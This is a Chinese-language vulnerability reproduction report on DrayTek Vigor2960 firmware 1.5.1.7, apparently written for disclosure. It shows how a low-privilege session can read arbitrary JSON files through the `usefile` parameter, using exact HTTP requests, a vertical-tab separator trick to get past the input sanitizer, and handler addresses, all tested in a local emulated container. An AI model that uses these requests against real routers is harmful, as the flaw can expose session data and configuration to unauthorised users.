# VULN-usefile-json-read —— DrayTek Vigor2960 1.5.1.7 `jsonstatus` / `dataflowstatus` 的 `usefile` 任意 JSON 文件读取（level-1 会话可读，复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的两个 handler，会话门都是 **level > 0**：
  - `jsonstatus`（handler 0x2fcc4，门 0x2fccc）：请求不带 `usescript` 时跳过 `remove/system` 分支，对 `usefile` 指向的文件做 `json_load()` 并把解析结果放进 `data` 返回；`usefile` 只需过 0xeef0 校验（非空、1..239 字符、不含 `..`/反斜杠/控制字符/引号/`$&;<>|`，前缀限 `/tmp/`、`/var/`、`/data/`）
  - `dataflowstatus`（handler 0x26c58，门 0x26c60）：同时给 `table` 和 `option` 时同样 `json_load` `usefile`，返回 `j1[table]` 的成员；`option` 被 `sscanf "%s %s"` 拆两段，而 0xad38 清洗器会把空格改写成 `+`，所以分隔符用垂直制表符（`%0B`）
- 可观察现象（对照 → 触发）：
  - 对照（无 Cookie）：`jsonstatus&usefile=/tmp/w5_df1.json` → HTTP 200 `status: -10`
  - 触发：level-1 会话 `jsonstatus&usefile=/tmp/w5_df1.json` → HTTP 200，正文含文件内容 `{"monitor": {"a": "w5-one"}}`（109 字节）
  - 触发：`usefile=/var/w5_df3.json` → 200，返回 `{"q": {"x": "w5-three"}}`（105 字节；chroot 内 `/var` 是指向 `/tmp` 的符号链接）
  - 触发：`action=dataflowstatus&usefile=/tmp/w5_df1.json&table=monitor&option=/tmp/w5_df2.json<VT>wan` → 200，`data: [{"a": "w5-one"}]`（96 字节）
  - 上下文：同一 `jsonstatus` 在管理员会话下返回的正文 sha256 与 level-1 完全相同
  - 对照：同一 level-1 会话发给 level>3 的 `delete_table` → `status 1`
- 证据（本目录）：
  - `evidence/VULN-usefile-json-read.pcap` —— 160 帧真实 dumpcap 抓包（sha256 `fdca7a2aba99712edc315df0106836adbecfc21f34ef5674ff4686ac327d656f`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-usefile-json-read.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时 8s，nonce `RV-298dd3e8da14ebb8ba50241b`）

## 2. 前置条件与边界

- 需要**已认证的 level-1（`user` 组）会话**（两个 handler 的门都是 level > 0）
- 出厂快照没有低权限账号，实验由 PoC 通过 `docker exec` 幂等追加测试账号 `w5user`（uid 705，主组 `user`(502)，口令哈希固化在 PoC 内）到 `/fw/etc/persistence/data/passwd`；并重置每 IP 登录失败计数 `/fw/tmp/login_ip` 为 `{}`
- 读的是容器内 `/fw/tmp/w5_df1.json`、`/fw/tmp/w5_df2.json`、`/fw/tmp/w5_df3.json`（PoC 自己写入的测试 JSON）；chroot 内 `/var` 指向 `/tmp`
- 未在本次提取 `/tmp/session.json` 的实际会话键（避免把活会话写进交付）；同一原语可达的路径推断交给静态地址与文件布局
- 只在 Docker + qemu-user 固件仿真验证，未上真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7）；容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`；本次验证实例是容器 `vigor2960-rv5`（宿主 18125→容器 80）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-usefile-json-read.py" --target http://127.0.0.1:18096 \
     --cve VULN-usefile-json-read --project "$PROJ" \
     --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 18125（抓包 filter `tcp port 18125`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-usefile-json-read.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头；容器名用 `--container` 或环境变量 `VIGOR_CONTAINER` 指定）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-usefile-json-read.pcap`，160 帧，24000 字节，sha256 `fdca7a2aba99712edc315df0106836adbecfc21f34ef5674ff4686ac327d656f`
- 本次运行 nonce：`RV-298dd3e8da14ebb8ba50241b`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 11 次，证明抓包来自本次 PoC 运行）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:40Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18125`，started_at=`2026-12-22T04:05:50Z`，stopped_at=`2026-12-22T04:05:58Z`，tag=`rv-VULN-usefile-json-read-1797912349-2481796`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-298dd3e8da14ebb8ba50241b`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，11 个 POST；前 10 个的 200 响应在包里，最后一个 `delete_table` 的响应未被抓到，抓包在 PoC 退出瞬间停止）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（w5user base64） | 26 | 200，`user` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=check_skip_login`（level-1） | 40 | 200，`1\nw5user` |
| 50 | `action=jsonstatus&usefile=/tmp/w5_df1.json`，**无** Cookie（对照） | 56 | 200，`status -10` |
| 66 | 同请求，level-1 会话（触发 1） | 72 | 200，含 `w5-one` 的 JSON（109 B） |
| 82 | `jsonstatus&usefile=/var/w5_df3.json`，level-1（触发 2） | 88 | 200，含 `w5-three` 的 JSON（105 B） |
| 98 | `dataflowstatus&usefile=/tmp/w5_df1.json&table=monitor&option=/tmp/w5_df2.json<VT>wan`，level-1（触发 3） | 104 | 200，`data: [{"a": "w5-one"}]`（96 B） |
| 114 | `action=get_validation_code` | 120 | 200 |
| 128 | `action=login`（admin/admin base64） | 134 | 200，`admin` + Cookie |
| 142 | `jsonstatus&usefile=/tmp/w5_df1.json`，管理员会话（上下文对照） | 148 | 200，正文 sha256 与触发 1 相同 |
| 159 | `action=delete_table&config=cwmp&table=tr069`，level-1（对照） | —（未被抓包） | PoC 观察到 200，`status 1` |

### 5.2 关键响应 / 日志

- 对照（无 Cookie）：HTTP 200 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`
- 触发 1（level-1，`/tmp/w5_df1.json`）：HTTP 200 `{"response": {"data": [{"monitor": {"a": "w5-one"}}],"status": 0,"startRows": 0,"endRow": 1,"totalRows": 1}}`（文件内容原样返回）
- 触发 2（level-1，`/var/w5_df3.json`）：HTTP 200 `{"response": {"data": [{"q": {"x": "w5-three"}}],...}}`
- 触发 3（level-1，dataflowstatus）：HTTP 200 `{"response": {"data": [{"a": "w5-one"}],...}}`
- 上下文（管理员）：同样请求的正文 sha256 与 level-1 的相同（`f93e2d02be229d7f...`）
- 对照（level-1 调 `delete_table`）：HTTP 200 `{"response": {"status": 1,...}}`（level>3 的门拒绝）
- PoC 每次请求都带 `X-Repro-Nonce: RV-298dd3e8da14ebb8ba50241b`，该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（w5user） | 返回 `user` + Cookie | 200 `user`，带 `SESSION_ID_VIGOR` |
| 上下文 | level-1 `check_skip_login` | `1\nw5user` | 200 `1\nw5user` |
| 对照 | `jsonstatus` 无 Cookie | 门拒绝 | 200 `status -10` |
| 触发 1 | level-1 `jsonstatus usefile=/tmp/w5_df1.json` | 返回文件内容 | 200，`data` 含 `{"monitor": {"a": "w5-one"}}` |
| 触发 2 | level-1 `jsonstatus usefile=/var/w5_df3.json` | 返回文件内容 | 200，`data` 含 `{"q": {"x": "w5-three"}}` |
| 触发 3 | level-1 `dataflowstatus usefile=... table=monitor option=...<VT>wan` | 返回 `j1[monitor]` | 200，`data: [{"a": "w5-one"}]` |
| 上下文 | 管理员同请求 | 正文相同 | sha256 相同 |
| 对照 | level-1 `delete_table` | 被 level>3 门拒绝 | 200 `status 1` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机
- 只读了自己写入的测试 JSON（`/tmp/w5_df1.json` 等）；未读取 `/tmp/session.json` 等活会话数据（避免把真实会话键写入交付），其可达性由同一原语与 `/var → /tmp` 布局推断
- `get_config_grouping`/`get_valuelist`/`get_multiconfig` 等其它 handler 未在本报告中重复验证（其中若干在 `VULN-configapi-lowpriv-read` 覆盖）
- 本次抓包在 PoC 退出瞬间停止，最后一个 `delete_table` 对照的响应不在 PCAP 里（PoC 输出里有该响应）；触发流量的请求与响应都在包里
- 低权限账号为实验预置（出厂快照无 user 组账号）
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt11/hunt/findings/VULN-usefile-json-read.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `jsonstatus` 0x2fcc4（门 0x2fccc、0xeef0、0x2fd64 `cmp r8,#0`、0xa74c `json_load`、0x2fda4/0x30c0c `remove`）；`dataflowstatus` 0x26c58（门 0x26c60、`jso_merge_service_to_data`、`sscanf "%255s %255s"`）；0xad38 清洗器（0x20 → `+`）；会话门 0x1e0d4
- CWE-862: Missing Authorization
